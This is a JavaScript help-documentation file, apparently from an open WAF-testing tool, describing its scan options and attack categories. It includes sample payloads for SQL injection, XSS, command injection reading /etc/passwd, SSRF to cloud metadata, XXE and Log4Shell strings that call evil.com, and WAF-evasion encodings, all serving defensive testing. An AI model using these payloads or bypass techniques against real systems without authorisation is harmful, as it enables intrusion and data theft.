/*
 * Contextual help documentation for the WAF Checker Web UI.
 *
 * Pure data and helper functions with no DOM dependencies so Node tests can
 * load this file via node:vm and verify 100% coverage and accuracy against
 * packages/core and packages/worker/src/static/index.html.
 *
 * Uses var / function declarations (not top-level const / let) so vm.runInContext
 * exposes SETTING_HELP_DOCS, CATEGORY_HELP_DOCS, getHelpDoc, and formatHelpBadge
 * directly on the sandbox context object.
 */

var HELP_DELIVERY_LABELS = {
	ParamCheck: 'Query / Body',
	FileCheck: 'File Path',
	Header: 'HTTP Header',
};

var SETTING_HELP_DOCS = {
	followRedirect: {
		title: 'Follow 3xx redirects',
		section: 'Testing Options',
		summary: 'Follows HTTP 3xx redirect responses manually instead of stopping at the first redirect, testing the final in-scope destination.',
		details:
			'Requests disable automatic redirects and follow Location headers for up to 5 hops. Every hop is validated for SSRF safety and domain scope: if a redirect leaves the target domain (for example, to an external SSO host), probing stops and reports the original 3xx response. Status 301/302/303 switches the method to GET and drops the body, Content-Type, and Content-Length; 307/308 preserves method and body.',
		examples: [
			'301/302 Location: https://example.com/app -> followed (in-scope, max 5 hops)',
			'302 Location: https://sso.other-domain.com/ -> stops and reports 302',
		],
		note: 'Following redirects multiplies subrequests (up to 6 fetches per probe), reducing Worker page size and slowing scans on redirecting endpoints.',
	},
	caseSensitiveTest: {
		title: 'Case sensitive test',
		section: 'Testing Options',
		summary: 'Randomizes ASCII letter casing across payloads and the target hostname to detect case-sensitive WAF signatures.',
		details:
			'Flips roughly 50% of ASCII letters in each payload and in the URL hostname. For ParamCheck categories, randomization is seeded deterministically per payload so paginated scans keep consistent page boundaries; FileCheck, Header, and hostname casing randomize per run.',
		examples: [
			"' oR '1'='1",
			"<sCrIpT>AlErT('xSs')</ScRiPt>",
			'https://ExAmPlE.cOm/?test=...',
		],
		note: 'Recasing FileCheck filenames (such as .EnV instead of .env) can miss files on case-sensitive Unix/Linux servers.',
	},
	falsePositiveTest: {
		title: 'False Positive Test',
		section: 'Testing Options',
		summary: 'Sends legitimate, benign inputs instead of attack vectors to check whether your WAF blocks normal user traffic.',
		details:
			'Switches every selected category from attack vectors to benign test inputs and skips raw Open Redirect path probes. In the Web UI, status colors invert: 2xx (and 5xx) show green (allowed) while 403 shows red (false-positive block). Virtual patch suggestions, retest controls, and allow-list bypass overrides are hidden in this mode.',
		examples: [
			"John O'Connor",
			'SELECT * FROM products WHERE price > 100',
			'<p>Hello World</p>',
		],
		note: 'Local File Inclusion has no benign inputs and produces 0 probes in False Positive mode.',
	},
	useAdvancedPayloadsCheckbox: {
		title: 'WAF Bypass Payloads',
		section: 'Advanced Payloads',
		summary: 'Expands selected attack categories with their mapped curated bypass categories from ADVANCED_PAYLOADS (and the detected WAF vendor evasion set).',
		details:
			'When categories are filtered (Web UI or CLI --categories), enabling this flag automatically appends each selected category\'s mapped advanced set (for example, SQL Injection -> SQL Injection - Advanced Bypass, XSS -> XSS - Modern Bypasses, Prototype Pollution -> Prototype Pollution - Advanced Bypasses, CRLF/Smuggling/Cache Poisoning -> HTTP Header Injection - Advanced, UTF8/Unicode Bypass -> Unicode Normalization (NFKC) Evasion). If a WAF vendor is detected (Cloudflare, AWS WAF, Akamai, Google Cloud Armor, Azure Front Door, Imperva/Incapsula), its dedicated "<Vendor> Evasion" category is also added. Unfiltered API/CLI scans already include all 17 advanced categories in the default payload catalog (537 items with or without the flag).',
		examples: [
			"'UNION/*!50000SELECT*/1,2,3--",
			'\uFF1Cscript\uFF1Ealert(1)\uFF1C/script\uFF1E',
			'%2527/**/OR/**/1=1--',
		],
		note: 'Reproduced automatically during Retest because the scan snapshot preserves useAdvancedPayloads and detectedWAF. WAF Detection auto-checks this option when a vendor is detected.',
	},
	enhancedPayloads: {
		title: 'Enhanced Payloads',
		section: 'Advanced Payloads',
		summary: 'Adds pre-generated "<Category> - Encoded" sets alongside the base payload catalog.',
		details:
			'Passes enhancedPayloads=1 to /api/check. On the server, this lazily generates an extra "<Category> - Encoded" category for each base category using URL, double-URL, Unicode, HTML entity, hex, mixed-case, overlong UTF-8, and full-width encodings, plus SQL and XSS obfuscations.',
		examples: [
			"'%2520OR%2520'1'%253D'1",
			'\\u003cscript\\u003ealert(\\u0027xss\\u0027)\\u003c/script\\u003e',
			"'/**/OR/**/'1'='1",
		],
		note: 'Because "<Category> - Encoded" entries use separate category names, they apply mainly to unfiltered API/CLI scans. To expand the specific sidebar categories you selected in the Web UI, enable Encoding variations.',
	},
	useEncodingVariations: {
		title: 'Encoding variations',
		section: 'Advanced Payloads',
		summary: 'Dynamically expands each ParamCheck payload into multiple encoded and obfuscated evasion variants during the scan.',
		details:
			'For every ParamCheck payload, generates deduplicated URL-encoded, double-URL-encoded, Unicode-escaped (\\u0027), decimal/hex HTML entity, mixed-case, hex-escaped (0x27), overlong UTF-8 (%C0%AF), and full-width Unicode (NFKC) variants. SQL Injection and XSS categories also receive comment-splitting, whitespace substitutions, and tag/event-handler obfuscations.',
		examples: [
			"'%2520OR%2520'1'%253D'1",
			'&#60;script&#62;alert(&#39;xss&#39;)&#60;/script&#62;',
			'\uFF1C\uFF53\uFF43\uFF52\uFF49\uFF50\uFF54\uFF1E\uFF41\uFF4C\uFF45\uFF52\uFF54\uFF08\uFF07\uFF58\uFF53\uFF53\uFF07\uFF09\uFF1C\uFF0F\uFF53\uFF43\uFF52\uFF49\uFF50\uFF54\uFF1E',
		],
		note: 'Increases total requests by about 3-15x per ParamCheck category (average ranges from 3.0x on JWT Attack (Param) and 5.0x on Path Traversal/SSRF up to 14.9x on XSS), tagged as Advanced technique. Does not modify FileCheck or Header categories.',
	},
	autoDetectWAF: {
		title: 'Auto-detect WAF',
		section: 'Protocol Testing',
		summary: "Fingerprints the target's WAF vendor before scanning and tailors outbound payloads to that WAF.",
		details:
			'Calls /api/waf-detect once before paginated scanning: sends a clean baseline probe plus 4 active attack probes and scores headers, cookies, status codes, and body patterns against 51 WAF vendor signatures (plus Generic WAF), covering Cloudflare, AWS WAF, Imperva, Akamai, ModSecurity, F5 BIG-IP, Azure, Cloud Armor, and more. When a vendor is detected (confidence > 40), /api/check expands ParamCheck payloads with vendor-specific bypass variations and rewrites every outbound payload (including the original) with the vendor\'s first bypass transform, so the unmodified original payload is not sent verbatim.',
		examples: [
			'Cloudflare -> \\u0027, \\uFF07, \\u00A0',
			'AWS WAF -> NFKC full-width & \\u003D',
			'ModSecurity -> uni/**/on, sel/**/ect',
		],
		note: 'Sends up to 5 detection probes up front (the /cdn-cgi probe is skipped on Workers to avoid edge-header false positives) and replaces original ParamCheck strings with the vendor\'s first bypass variant. Also auto-checks WAF Bypass Payloads when a vendor is detected.',
	},
	httpManipulation: {
		title: 'HTTP Manipulation',
		section: 'Protocol Testing',
		summary: 'Sends ParamCheck payloads as real duplicated param=<enc>&param=<enc> HTTP Parameter Pollution (HPP) parameters on the wire.',
		details:
			'Sends httpManipulation=1 to /api/check. For ParamCheck requests without a URL {PAYLOAD} placeholder or POST/PUT JSON payloadTemplate, the scanner builds param=<encoded>&param=<encoded> and sends it with rawPayload=true so GET/DELETE transmit two separate query parameters and POST/PUT transmit two separate application/x-www-form-urlencoded body parameters (including on trusted-UA, IP-header, and Host:port bypass probes). If Buffer Padding Evasion is also enabled, it combines both as junk=xxxx...&param=<encoded>&param=<encoded>.',
		examples: [
			"GET /?param='%20OR%20'1'%3D'1&param='%20OR%20'1'%3D'1",
			"POST body: param='%20OR%20'1'%3D'1&param='%20OR%20'1'%3D'1",
		],
		note: 'When the URL contains {PAYLOAD} or a POST/PUT JSON payloadTemplate is set, safe placeholder substitution is preserved without rawPayload. In the Web UI, Request Body Template is pre-filled with {"test":"{PAYLOAD}"}, so clear it to send HPP (param=...&param=...) in a POST/PUT body. SSRF validation still runs on the final constructed URL. For standalone HTTP verb tampering (PATCH, TRACE) and method-override header tests (X-HTTP-Method-Override), use the HTTP Tests button (/api/http-manipulation).',
	},
	enablePadding: {
		title: 'Buffer Padding Evasion',
		section: 'Protocol Testing',
		summary: 'Prepends a configurable junk buffer (8 KB, 16 KB, 64 KB, or 128 KB) before each ParamCheck payload to test WAF inspection size limits.',
		details:
			'Sends enablePadding=1 and the chosen size (8kb, 16kb, 64kb, or 128kb) to /api/check. Prepends junk=xxx...&test=<encoded> to each ParamCheck payload to push the attack past common inspection cutoffs (such as 16 KB on AWS WAF or 128 KB on Cloudflare). Sent as query string on GET/DELETE or form body on POST/PUT (unless a JSON body template is active).',
		examples: [
			'junk=xxxx...(16,384 bytes)&test=%27%20OR%20%271%27%3D%271',
			'junk=xxxx...(131,072 bytes)&test=%3Cscript%3Ealert(1)%3C%2Fscript%3E',
		],
		note: 'Applies to ParamCheck payloads only. When combined with HTTP Manipulation (and no {PAYLOAD} or JSON template is active), sends junk=xxx...&param=<encoded>&param=<encoded>; if {PAYLOAD} or a body template is active alongside HTTP Manipulation, sends padding without HPP. Large sizes (64 KB / 128 KB) increase bandwidth and may return 414 URI Too Long on GET; combine with POST to probe body inspection limits.',
	},
	spoofUserAgent: {
		title: 'Legit User-Agent bypass test',
		section: 'Protocol Testing',
		summary: 'Replays WAF-blocked (403/406) requests pretending to be trusted crawlers, link-unfurlers, monitors, and AI bots to detect User-Agent allow-list bypasses.',
		details:
			'Enabled by default. Whenever a request is blocked with 403 or 406, the scanner replays the exact same request using 26 curated trusted bot identities (search crawlers like Googlebot, Bingbot, YandexBot, DuckDuckBot, Applebot; link previewers like Slackbot, Discordbot, TelegramBot, WhatsApp; uptime monitors like UptimeRobot, Pingdom; and AI bots like GPTBot, ChatGPT-User, ClaudeBot, PerplexityBot). The first identity (Googlebot) runs alone; the rest run up to 4 concurrently and stop launching new probes on the first bypass.',
		examples: [
			'User-Agent: Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
			'User-Agent: Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)',
			'User-Agent: Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; GPTBot/1.3; +https://openai.com/gptbot',
		],
		note: 'Automatically skipped for the User-Agent attack category (where the payload itself is the User-Agent header). Can add up to 26 extra requests per blocked probe and lowers UI concurrency to 2.',
	},
	spoofIpHeaders: {
		title: 'Trusted IP Header bypass test',
		section: 'Protocol Testing',
		summary: 'Replays WAF-blocked (403/406) requests with spoofed proxy IP headers to detect over-trusted loopback or private IP allow-lists.',
		details:
			'Enabled by default. On any blocked 403/406 response, the scanner replays the request attaching 10 curated proxy headers (X-Forwarded-For with 127.0.0.1, 10.0.0.1, and 192.168.1.1; X-Real-IP, True-Client-IP, X-Cluster-Client-IP, X-Originating-IP, and X-Client-IP with 127.0.0.1; Forwarded: for=127.0.0.1;by=127.0.0.1; and X-Forwarded-Host: localhost). Probes the first header alone, then up to 4 concurrently, stopping on the first bypass.',
		examples: [
			'X-Forwarded-For: 127.0.0.1',
			'X-Real-IP: 127.0.0.1',
			'Forwarded: for=127.0.0.1;by=127.0.0.1',
		],
		note: 'For Header categories, automatically skips any header name already present in the tested payload (for example, avoids overwriting X-Forwarded-For during IP Bypass checks). Can add up to 10 extra requests per blocked probe.',
	},
	testHostPortBypass: {
		title: 'Host:port bypass test (CLI-only effect)',
		section: 'Protocol Testing',
		summary: "Replays WAF-blocked (403/406) requests with the scheme's default port appended to Host (:443 or :80) to detect strict Host-header rules.",
		details:
			'Disabled by default. On a blocked 403/406 response (when no custom Host header is set and the URL has no non-default port), the scanner re-issues the request with Host: <hostname>:443 (HTTPS) or :80 (HTTP). Virtual-host rejections (400, 404, 421, 5xx) are ignored; only 2xx/3xx or responses structurally matching a non-blocked baseline count as a bypass.',
		examples: [
			'Host: example.com:443',
			'Host: example.com:80',
		],
		note: 'CLI-only wire effect: Cloudflare Workers fetch() normalizes and strips default ports (:80/:443) on the edge, so Web UI runs cannot reliably send wire-level Host:port headers. Use @waf-checker/cli (--test-host-port-bypass) for accurate testing.',
	},
	testHttpVersionBypass: {
		title: 'HTTP version bypass test (CLI-only effect)',
		section: 'Protocol Testing',
		summary: 'Replays WAF-blocked (403/406) requests over alternate HTTP protocol versions (HTTP/2 and HTTP/1.0) to detect protocol-specific WAF rule gaps.',
		details:
			'Disabled by default in the Web UI (enabled by default in the CLI). On a blocked 403/406 response, the scanner replays the same target URL, method, payload, and custom headers (standard transport headers such as Accept/Accept-Language may differ) over HTTP/2 (for https:// targets) and HTTP/1.0 (for http:// and https:// targets). Protocol/routing rejections (400, 404, 421, 426, 5xx) are ignored; only 2xx/3xx or responses structurally matching a non-blocked baseline count as a bypass.',
		examples: [
			'curl --http2 -i -g https://example.com/?test=...',
			'curl --http1.0 -i -g https://example.com/?test=...',
		],
		note: 'CLI-only wire effect: Cloudflare Workers fetch() does not allow selecting HTTP protocol versions (HTTP/2 vs HTTP/1.0), so Web UI runs treat this flag as a safe no-op. Use @waf-checker/cli (enabled by default; disable with --no-http-version-bypass) for real wire-level testing.',
	},
	calibrateBaseline: {
		title: 'Baseline Calibration',
		section: 'Protocol Testing',
		summary: 'Captures one benign reference response before scanning so results can distinguish real WAF blocks from origin 403s, soft-block pages, and baseline bot challenges.',
		details:
			'Enabled by default. Sends one harmless probe (waf_baseline_check_9a7c) using the first selected method and computes a structural body fingerprint (ignoring dynamic timestamps, UUIDs, ray IDs, and 4+ digit numbers). Matching origin 403/406 responses without explicit WAF signals are flagged Origin 403 (inconclusive); 200/400 bodies diverging from a 200 baseline with security rejection phrases are flagged Soft Block (blocked); if the benign request itself gets a bot challenge, challenged probes are flagged Challenged on baseline (inconclusive). The baseline is reused across scan pages via the x-waf-baseline header.',
		examples: [
			'Benign probe: ?test=waf_baseline_check_9a7c',
			'Tags: Origin 403 | Soft Block | Challenged on baseline',
		],
		note: 'For FileCheck probes (Sensitive Files and Open Redirect path probes), a root-URL Origin 403 baseline is intentionally ignored so root auth does not mask path-level WAF blocks.',
	},
};

var CATEGORY_HELP_DOCS = {
	'SQL Injection': {
		title: 'SQL Injection',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Tests whether the WAF blocks classic and obfuscated SQL injection attempts aimed at manipulating backend database queries.',
		details:
			'Sends 19 ParamCheck payloads (boolean tautologies, UNION/comment tricks, time-based SLEEP/WAITFOR, double-URL encoding, tab/Unicode/hex obfuscations, and MySQL version comments) as ?test=<encoded> on GET/DELETE, form/JSON body on POST/PUT, or at {PAYLOAD} if present. Includes 14 benign inputs for False Positive Test mode.',
		examples: [
			"' OR '1'='1",
			'1; DROP TABLE notablewaftest17 --',
			"'UNION/*!50000SELECT*/1,2,3--",
		],
		note: 'Supports Encoding variations and Auto-detect WAF vendor bypasses, which also add SQL-specific comment and whitespace obfuscations.',
	},
	XSS: {
		title: 'XSS',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Checks whether cross-site scripting payloads (script tags, event handlers, javascript: URIs, and encoded variants) are blocked.',
		details:
			'Sends 17 ParamCheck payloads covering <script>, <img>/<svg>/<body>/<details> event handlers, javascript: URIs, polyglot XSS, double-URL encoding, Unicode escapes, HTML entities, and mixed casing. Delivered via ?test=<encoded> on GET/DELETE, body on POST/PUT, or {PAYLOAD}. Includes 9 benign HTML inputs for False Positive Test mode.',
		examples: [
			"<script>alert('xss')</script>",
			"<svg/onload=alert('xss')>",
			'<details open ontoggle=alert(1)>',
		],
		note: 'Supports Encoding variations and Auto-detect WAF vendor bypasses, adding tag/attribute separator and event-handler case obfuscations.',
	},
	'Command Injection': {
		title: 'Command Injection',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Tests protection against OS command execution payloads using shell chaining and subshell substitution operators.',
		details:
			'Sends 7 ParamCheck payloads containing shell metacharacters ($(), |, ;, &) paired with benign-target commands (cat /etc/passwd, ls -la, whoami, id, ping, nc) via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 5 benign inputs for False Positive Test mode.',
		examples: [
			'$(cat /etc/passwd)',
			'| cat /etc/passwd',
			'; ls -la',
		],
		note: 'Payloads test WAF signature inspection only; no destructive commands are intended to run on the target.',
	},
	'Path Traversal': {
		title: 'Path Traversal',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Verifies whether directory traversal sequences targeting Unix and Windows system files are filtered in request parameters.',
		details:
			'Sends 5 ParamCheck payloads using Unix ../, Windows ..\\, percent-encoded %2F, and illegal overlong UTF-8 (%c0%af) traversal sequences via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 12 benign file-path inputs for False Positive Test mode.',
		examples: [
			'../../etc/passwd',
			'..\\..\\..\\..\\..\\..\\windows\\win.ini',
			'..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
		],
		note: 'If your endpoint expects a file path in the URL path itself, use the {PAYLOAD} placeholder to place the traversal directly there.',
	},
	SSRF: {
		title: 'SSRF',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Checks whether server-side request forgery URLs targeting loopback addresses, file schemes, and cloud metadata services are blocked.',
		details:
			'Sends 20 ParamCheck payloads covering 127.0.0.1/[::1], IPv6-mapped IPv4, octal/hex/decimal/short IP encodings, nip.io, file://, AWS/GCP/Azure/Oracle/Alibaba metadata endpoints, and an OAST canary hostname via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 10 benign URL inputs for False Positive Test mode.',
		examples: [
			'http://169.254.169.254/latest/meta-data/',
			'http://metadata.google.internal/computeMetadata/v1/',
			'http://[::ffff:127.0.0.1]',
		],
		note: 'Use the {PAYLOAD} placeholder when testing a specific webhook, proxy, or URL-fetch parameter.',
	},
	'Local File Inclusion': {
		title: 'Local File Inclusion',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Tests whether stream wrappers, absolute system file paths, traversal strings, and null-byte bypasses for LFI are blocked.',
		details:
			'Sends 6 ParamCheck payloads (php://filter base64 wrapper, /etc/passwd, Windows win.ini, /proc/self/environ, and null-byte .php%00.jpg) via ?test=<encoded>, POST/PUT body, or {PAYLOAD}.',
		examples: [
			'php://filter/convert.base64-encode/resource=index.php',
			'/proc/self/environ',
			'index.php%00.jpg',
		],
		note: 'This category has no benign inputs, so it is skipped when False Positive Test mode is enabled.',
	},
	'Sensitive Files': {
		title: 'Sensitive Files',
		section: 'Attack Category',
		delivery: 'FileCheck',
		summary: 'Probes for publicly exposed dotfiles, VCS metadata, configs, backups, archives, SQL dumps, logs, scripts, and private keys.',
		details:
			'Sends 72 FileCheck probes as direct GET requests to origin-root paths (https://host/<file>) regardless of the HTTP methods checked in the right panel. Includes 9 benign asset paths (index.html, robots.txt, etc.) for False Positive Test mode.',
		examples: [
			'.git/config',
			'.env',
			'wp-config.php',
		],
		note: 'Inspects 200 OK response content to discard HTML/SPA catch-all shells, and ignores a root-URL Origin 403 baseline so root auth does not mask path-level WAF blocks.',
	},
	'Open Redirect': {
		title: 'Open Redirect',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		hasPathPayloads: true,
		summary: 'Tests both parameter-based and raw path-based open redirect vectors pointing to an attacker-controlled canary host (evil.com).',
		details:
			'Sends 6 ParamCheck payloads (?test=<encoded>, POST/PUT body, or {PAYLOAD}) plus 7 raw GET pathPayloads (such as /%2fevil.com) sent verbatim without re-encoding to the origin root. Includes 1 benign path (/login?Redirect=/) for False Positive Test mode.',
		examples: [
			'//evil.com',
			'/login?Redirect=http://evil.com',
			'/%2fevil.com',
		],
		note: 'Checks 3xx Location and Refresh headers for redirects to evil.com; path probes are skipped in False Positive Test mode. Use the Open Redirect action button or CLI open-redirect for same-site hop following or custom canary hosts.',
	},
	SSTI: {
		title: 'SSTI',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Checks whether server-side template injection expressions across major template engines are blocked.',
		details:
			'Sends 24 ParamCheck payloads targeting Jinja2/Flask, Twig, Velocity, ERB, Ruby, AngularJS, Go templates, SpEL, FreeMarker, Mako, Smarty, Handlebars, and Pug/Jade via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 7 benign template strings for False Positive Test mode.',
		examples: [
			'{{7*7}}',
			'${T(java.lang.System).getenv()}',
			'<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
		],
		note: 'A strong WAF blocks both arithmetic probes like {{7*7}} and RCE/object-traversal expressions without blocking harmless brace syntax.',
	},
	XXE: {
		title: 'XXE',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Tests protection against XML External Entity (XXE) declarations, parameter entities, external DTD fetches, and file disclosure.',
		details:
			'Sends 10 ParamCheck XML payloads (DOCTYPE/ENTITY file:///etc/passwd, win.ini, /dev/random, php://filter, parameter entities, and external DTDs) via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 10 benign XML inputs for False Positive Test mode.',
		examples: [
			'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \'file:///etc/passwd\'>]><foo>&xxe;</foo>',
			'<!DOCTYPE data [<!ENTITY % file SYSTEM \'file:///etc/passwd\'> %file;]>',
			'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM \'http://evil.com/evil.dtd\'> %xxe;]>',
		],
		note: 'Pair with POST and Content-Type: application/xml in Custom Headers when testing XML API endpoints.',
	},
	'NoSQL Injection': {
		title: 'NoSQL Injection',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Tests whether MongoDB/NoSQL query operator injections ($gt, $ne, $where, $or) are caught by the WAF.',
		details:
			'Sends 5 ParamCheck JSON-operator payloads via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 10 benign JSON objects for False Positive Test mode.',
		examples: [
			'{"$ne":null}',
			'{"username": {"$ne": null}, "password": {"$ne": null}}',
			'{"$where": "this.password == this.passwordConfirm"}',
		],
		note: 'Enable POST or PUT with a JSON body template when auditing JSON login or search APIs.',
	},
	'GraphQL Injection': {
		title: 'GraphQL Injection',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Checks whether GraphQL introspection, query batching, alias abuse, directives, and sensitive mutations are filtered.',
		details:
			'Sends 10 ParamCheck payloads covering __schema/__typename introspection, batched query arrays, aliased fields, @deprecated/@skip directives, and a sample deleteUser mutation via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 5 benign GraphQL queries for False Positive Test mode.',
		examples: [
			'{"query":"{__schema{types{name}}}"}',
			'[{"query":"{__typename}"},{"query":"{__typename}"}]',
			'{"query":"mutation { deleteUser(id: 1) { success } }"}',
		],
		note: 'Enable POST when targeting a GraphQL endpoint that expects JSON request bodies.',
	},
	'JWT Attack (Header)': {
		title: 'JWT Attack (Header)',
		section: 'Attack Category',
		delivery: 'Header',
		summary: 'Tests whether the WAF inspects Authorization Bearer JWT headers for alg:none, external jku, embedded jwk, and kid traversal attacks.',
		details:
			'Sends 5 Header payloads as raw Authorization: Bearer HTTP headers across every selected HTTP method (custom headers are merged in; {PAYLOAD} is substituted if present). Includes 3 benign Authorization headers for False Positive Test mode.',
		examples: [
			'Authorization: Bearer <header:{"alg":"none","typ":"JWT"}>.<payload:{"sub":"admin","admin":true}>.',
			'Authorization: Bearer <header:{"alg":"HS256","jku":"http://attacker.com/jkeys.json"}>.<payload>.<sig>',
			'Authorization: Bearer <header:{"alg":"HS256","kid":"../../../dev/null"}>.<payload>.<sig>',
		],
		note: 'Actual wire requests send base64url-encoded JWT structures (shown decoded above for readability). Header categories are not expanded by Encoding variations.',
	},
	'JWT Attack (Param)': {
		title: 'JWT Attack (Param)',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Tests whether forged JWTs (alg:none, external jku, kid path traversal) are blocked when passed inside query or body parameters.',
		details:
			'Sends 4 ParamCheck forged JWT payloads via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 3 benign token strings for False Positive Test mode.',
		examples: [
			'<header:{"alg":"none","typ":"JWT"}>.<payload:{"sub":"admin","admin":true}>.',
			'<header:{"alg":"HS256","jku":"http://attacker.com"}>.<payload>.<sig>',
			'<header:{"alg":"HS256","kid":"../../../dev/null"}>.<payload>.<sig>',
		],
		note: 'Actual wire requests send base64url-encoded JWT strings (shown decoded above for readability).',
	},
	'Prototype Pollution (JSON Body)': {
		title: 'Prototype Pollution (JSON Body)',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Checks whether JavaScript prototype pollution keys (__proto__, constructor.prototype) inside JSON objects are blocked.',
		details:
			'Sends 4 ParamCheck JSON payloads targeting __proto__, constructor.prototype, toString, and valueOf via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 3 benign JSON inputs for False Positive Test mode.',
		examples: [
			'{"__proto__":{"polluted":true}}',
			'{"constructor":{"prototype":{"polluted":true}}}',
			'{"__proto__":{"toString":1}}',
		],
		note: 'Enable POST or PUT so payloads are delivered in a request body against JSON APIs (use Request Body Template with {PAYLOAD} for nested fields).',
	},
	'Prototype Pollution (URL/Param)': {
		title: 'Prototype Pollution (URL/Param)',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Tests detection of query-parameter prototype pollution syntax including bracket, dot, encoded, and nested-keyword bypasses.',
		details:
			'Sends 9 ParamCheck payloads using __proto__[...], __proto__., constructor.prototype, percent-encoded brackets (%5B/%5D), nested __pro__proto__to__, and toString/valueOf overrides via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 6 benign inputs for False Positive Test mode.',
		examples: [
			'__proto__[polluted]=true',
			'constructor.prototype.polluted=true',
			'__pro__proto__to__[polluted]=true',
		],
		note: 'Pair with Auto-detect WAF to add vendor-specific Unicode, comment, and double-encoded __proto__ bypasses.',
	},
	'LDAP Injection': {
		title: 'LDAP Injection',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Checks whether LDAP search filter breakout expressions are blocked before reaching directory services.',
		details:
			'Sends 3 ParamCheck payloads containing wildcard and boolean filter breakouts via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 11 benign LDAP attributes for False Positive Test mode.',
		examples: [
			'*)(|(uid=*))',
			'*))(objectClass=*))(|(objectClass=*)',
			'admin)(|(password=*))',
		],
		note: 'Focuses on directory authentication and user-lookup filter evasion patterns.',
	},
	'CRLF Injection': {
		title: 'CRLF Injection',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Tests whether carriage-return/line-feed sequences used for HTTP response splitting and header injection are blocked.',
		details:
			'Sends 4 ParamCheck payloads containing URL-encoded %0d%0a, raw \\r\\n, and double-encoded %250d%250a header injections (Set-Cookie, Location, Content-Length) via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 4 benign inputs for False Positive Test mode.',
		examples: [
			'%0d%0aSet-Cookie: malicious=true',
			'%0d%0aContent-Length:0',
			'%250d%250aContent-Length:0',
		],
		note: 'Helps catch missing decoding/normalization rules before values are reflected into response headers.',
	},
	'HTTP Parameter Pollution': {
		title: 'HTTP Parameter Pollution',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Checks whether duplicated, case-varied, bracketed, or alternate-delimiter parameter patterns trigger WAF inspection.',
		details:
			'Sends 17 ParamCheck payloads testing repeated keys with &, ;, ,, |, spaces, array brackets ([]), mixed casing (param/Param), and percent-encoded key names (%70%61%72%61%6d) via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 10 benign multi-parameter strings for False Positive Test mode.',
		examples: [
			'param=1&param=2',
			'user=admin&user=guest',
			'param=1&%70%61%72%61%6d=2',
		],
		note: 'Tests HPP patterns directly inside the test parameter (or verbatim wherever {PAYLOAD} is placed in the URL).',
	},
	'User-Agent': {
		title: 'User-Agent',
		section: 'Attack Category',
		delivery: 'Header',
		summary: 'Tests WAF filtering of anomalous, scanner-signature, and injection-bearing User-Agent request headers.',
		details:
			'Sends 14 Header payloads as raw User-Agent headers across every selected HTTP method: empty UA, null byte, Googlebot, scanner tools (Fuzz Faster U Fool, feroxbuster, gobuster), a bare Firefox string, and SQLi/XSS/SSTI/XXE/CRLF/LDAP/Log4Shell strings inside User-Agent. Includes 10 benign browser/client headers for False Positive Test mode.',
		examples: [
			'User-Agent: ${jndi:ldap://evil.com/a}',
			"User-Agent: <script>alert('xss')</script>",
			'User-Agent: gobuster/3.1.0',
		],
		note: 'Automatically skips Legit User-Agent bypass test because the tested payload itself is the User-Agent header.',
	},
	'IP Bypass': {
		title: 'IP Bypass',
		section: 'Attack Category',
		delivery: 'Header',
		summary: 'Tests whether the WAF or origin blindly accepts spoofed loopback/client-IP forwarding headers.',
		details:
			'Sends 12 Header payloads across every selected HTTP method using X-Forwarded-For, X-Remote-IP, X-Remote-Addr, X-Client-IP, and X-Real-IP with 127.0.0.1, ::1, octal, decimal, short-form loopback, and chained values. Includes 10 benign public-IP headers (RFC 5737 TEST-NET addresses) for False Positive Test mode.',
		examples: [
			'X-Forwarded-For: 127.0.0.1',
			'X-Real-IP: 127.0.0.1',
			'X-Forwarded-For: 127.0.0.1, ::1',
		],
		note: 'During Trusted IP Header bypass test, any header name already present in the tested payload is automatically skipped to avoid overwriting it.',
	},
	'HTTP Request Smuggling': {
		title: 'HTTP Request Smuggling',
		section: 'Attack Category',
		delivery: 'ParamCheck',
		summary: 'Tests whether WAF signatures detect HTTP request-smuggling syntax (chunked Transfer-Encoding and embedded HTTP/1.1 requests).',
		details:
			'Sends 2 ParamCheck payloads containing Transfer-Encoding: chunked and raw HTTP/1.1 request-line sequences via ?test=<encoded>, POST/PUT body, or {PAYLOAD}. Includes 10 benign HTTP-header strings for False Positive Test mode.',
		examples: [
			'Transfer-Encoding: chunked\\r\\n0\\r\\n\\r\\nGARBAGE',
			'0\\r\\n\\r\\nGET / HTTP/1.1\\r\\nHost: example.com',
		],
